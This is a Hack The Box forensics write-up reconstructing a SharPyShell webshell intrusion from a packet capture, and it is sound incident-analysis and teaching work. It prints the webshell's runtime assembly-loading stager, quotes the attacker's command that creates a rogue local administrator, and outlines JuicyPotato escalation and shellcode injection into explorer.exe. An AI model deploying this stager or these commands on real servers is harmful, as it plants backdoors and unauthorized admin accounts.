---
type: challenge
platform: Hack The Box
category: "forensics"
difficulty: "hard"
status: Documents
date_started: 2026-06-09
date_completed: 2026-06-09
tags:
  - htb
  - challenge
---

# Window's Infinity Edge

## Overview

> [!note] Challenge Scenario
>
> > A motivated APT group has breached our company and utilized custom tooling. We've identified the implants on compromised systems and remediated the infection using advanced AntiVirus X. However, one server seems clean but has been exhibiting suspicious traffic. Can you spot something we could have missed while cleaning this system?
>
> We are given a single PCAP (ZIP password `hackthebox`). The hint "one server seems clean but suspicious traffic" + "something we could have missed while cleaning" strongly points at a **fileless, in-memory implant** that survived file-based AV remediation. The goal is to reconstruct the attacker's actions and recover the hidden flag.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

- PCAP: 4403 packets, ~5 MB, captured 2019-11-12.
- Victim: `192.168.200.8` (IIS 8.5, Windows Server 2012 R2). Attacker: `109.70.100.19`.
- Protocol hierarchy: only HTTP over TCP, 3 TCP streams.

```bash
tshark -r 2019-11-12_21:00:30-EXT07.pcap -q -z io,phs
tshark -r 2019-11-12_21:00:30-EXT07.pcap -Y http.request -T fields -e http.request.method -e http.request.uri
```

This reveals a `GET/POST /webapp/upload.aspx` (file upload) followed by many `POST /webapp/shell.aspx` with `Content-Type: multipart/form-data` containing a `data` field — a classic webshell C2 channel.

### Identify the webshell — SharPyShell (antonioCoco)

Following the upload stream (`tcp.stream 1`) recovers a multipart upload of `shell.aspx`. Extracting the `.aspx` body shows the SharPyShell stager:

```csharp
string p = "4d65bdbad183f00203b1e80cf96fba549663dabeab12fab153a921b346975cdd";
string r = Request.Form["data"];
ulong[] int_arr   = new ulong[] { /* 768 entries */ };
ulong[] int_arr_r = new ulong[] { /* 768 entries */ };
for (int i = 0; i < int_arr.Length; i++)
    int_arr[i] = int_arr[i] * 345300 + int_arr_r[i];
byte[] a = new byte[int_arr.Length * 8];
Buffer.BlockCopy(int_arr, 0, a, 0, a.Length);
Assembly aS = Assembly.Load(a);
object o   = aS.CreateInstance("SharPy");
MethodInfo mi = o.GetType().GetMethod("Run");
object oU  = mi.Invoke(o, new object[] { r, p });
Response.Write(oU);
```

So the real logic lives in a .NET assembly that is _reassembled at runtime_ from two `ulong[768]` arrays, then `Assembly.Load`-ed and invoked via `SharPy.Run(data, p)`.

## Exploitation

### Step 1 — Reconstruct the hidden .NET assembly

Parse both arrays from `shell.aspx`, recompute each element `(a[i]*345300 + b[i]) mod 2^64`, pack little-endian and concatenate:

```python
import re, struct

src = open("shell.aspx").read()
arrs = re.findall(r"new ulong\[\]\s*\{([^}]*)\}", src)
a = [int(x, 0) for x in arrs[0].replace("UL", "").split(",") if x.strip()]
b = [int(x, 0) for x in arrs[1].replace("UL", "").split(",") if x.strip()]


out = b"".join(struct.pack("<Q", (a[i] * 345300 + b[i]) & 0xFFFFFFFFFFFFFFFF)
                for i in range(len(a)))
open("SharPy.dll", "wb").write(out)          # 6144 bytes, starts with 'MZ' -> PE32 .NET DLL
```

`strings SharPy.dll` reveals: `infinity_edgehtb`, `runtime_compiler_aes.dll`, `SharPy`, `ConvertHexStringToByteArray`, `AESEnc`, `AESDec`, `Rijndael`.

### Step 2 — Recover the crypto parameters from IL

```bash
ikdasm SharPy.dll > SharPy.il      # or: monodis SharPy.dll
```

`SharPy.Run(code, password)` does:

- **KEY** = `ConvertHexStringToByteArray(password)` → the 32-byte (AES-256) key = hex-decoded value of `p`.
- **IV** = a static 16-byte array initialized from a `PrivateImplementationDetails` field whose bytes are
  `69 6E 66 69 6E 69 74 79 5F 65 64 67 65 68 74 62` = ASCII **`infinity_edgehtb`**.
- Decrypt: `Convert.FromBase64String(data)` → `AESDec` (Rijndael, CBC, PKCS7) → UTF-8 C# source.
- The C# source is compiled in-memory (`CSharpCodeProvider`), class `SharPyShell` is instantiated, method `ExecRuntime` is invoked, and the output is AES-encrypted + base64 for the HTTP response.

Therefore **both** the POST `data` parameter and **every HTTP response body** are:

```
AES-256-CBC, key = bytes.fromhex(p), IV = b"infinity_edgehtb", padding = PKCS7
```

### Step 3 — Decrypt the entire C2 session

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
import base64

KEY = bytes.fromhex("4d65bdbad183f00203b1e80cf96fba549663dabeab12fab153a921b346975cdd")
IV  = b"infinity_edgehtb"

def dec(b64):
    ct = base64.b64decode(b64)
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)


# Requests: multipart form-data, extract value of name="data"
# Responses: body is base64(AES(...))  -> dec(body)
```

Reassembling stream 0 and decrypting yields **32 command stubs** and **33 responses**. Attack chain:

1. Recon: `whoami` / `systeminfo` / `dir` — runs as `iis apppool\defaultapppool`, **`SeImpersonatePrivilege` enabled**.
2. Modules dropped to `C:\Windows\Temp\...`.
3. Sharpup-style privesc check confirms `SeImpersonatePrivilege`.
4. Process injection of a 349184-byte shellcode into a spawned `cmd.exe`.
5. **JuicyPotato** with CLSID `{4991d34b-80a1-4291-83b6-3328366b9097}` → impersonate `NT AUTHORITY\SYSTEM` → `CreateProcessWithTokenW`.
6. A thread-parameters blob (gzip, base64 `H4sI...`) decompresses to the elevated command:

```bat
cmd /c "net user /add admin_infinity ""Password2!"" /Y & net localgroup Administrators admin_infinity /add & echo xGk89_Ew > C:\xor.k"
```

→ creates local admin `admin_infinity:Password2!` and writes the XOR key **`xGk89_Ew`** to `C:\xor.k`.

7. `whoami` confirms `win-nqb1dmlmhve\admin_infinity` in Administrators with full privileges.
8. **Final injection**: a second gzip/base64 shellcode (501 bytes after decompression) is injected into **explorer.exe (PID 136)** running as `admin_infinity` and left as an async background thread — the **persistent, fileless in-memory implant**.
9. The attacker deletes `shell.aspx` and cleans `C:\Windows\Temp` — explaining the "clean server, suspicious traffic" scenario.

To extract the gzip/base64 payloads:

```python
import gzip, base64
blob = base64.b64decode(b64_h4si)          # starts with 'H4sI' = gzip magic
explorer_shellcode = gzip.decompress(blob)  # 501 bytes
open("explorer_shellcode.bin", "wb").write(explorer_shellcode)
```

### Step 4 — Avoid the decoy flag

One decrypted command literally runs:

```bat
echo HTB{TH1s_1s_N0t_4_TRo11}
```

This is an explicit troll / **decoy flag** — _not_ the answer.

### Step 5 — Recover the real flag from the fileless implant

The injected `explorer.exe` shellcode (`explorer_shellcode.bin`, 501 bytes) contains the literal string `c:\xor.k` and a body of XOR-obfuscated bytes. XOR the shellcode body with the key the attacker himself stashed in `C:\xor.k` (`xGk89_Ew`), with alignment offset 4:

```python
data = open("explorer_shellcode.bin", "rb").read()
key  = b"xGk89_Ew"
off  = 4   # alignment offset of the encoded region
body = data[off:]
dec  = bytes(c ^ key[i % len(key)] for i, c in enumerate(body))
print(dec)
# -> cmd.exe /c echo HTB{REDACTED} > C:\windows\temp\infinity_edge\flag.txt
```

The XOR-decoded command reveals the embedded flag that the in-memory implant would have written — the thing the defenders "could have missed while cleaning."

> [!info] Additional Notes
>
> ### Indicators of Compromise
>
> - Webshell C2: `POST /webapp/shell.aspx`, `multipart/form-data` field `name="data"`, AES-256-CBC encrypted (SharPyShell).
> - Hardcoded AES key (hex `p`): `4d65bdbad183f00203b1e80cf96fba549663dabeab12fab153a921b346975cdd`; IV = ASCII `infinity_edgehtb`.
> - JuicyPotato CLSID: `{4991d34b-80a1-4291-83b6-3328366b9097}` (BITS) → SYSTEM token impersonation.
> - Rogue local admin: `admin_infinity` / `Password2!` (added to Administrators).
> - Dropped key file: `C:\xor.k` containing `xGk89_Ew`.
> - Fileless implant: 501-byte shellcode injected into `explorer.exe` (PID 136); references `c:\xor.k`; writes `C:\windows\temp\infinity_edge\flag.txt`.
> - Decoy flag: `HTB{TH1s_1s_N0t_4_TRo11}`.

## Flag

`HTB{...}`
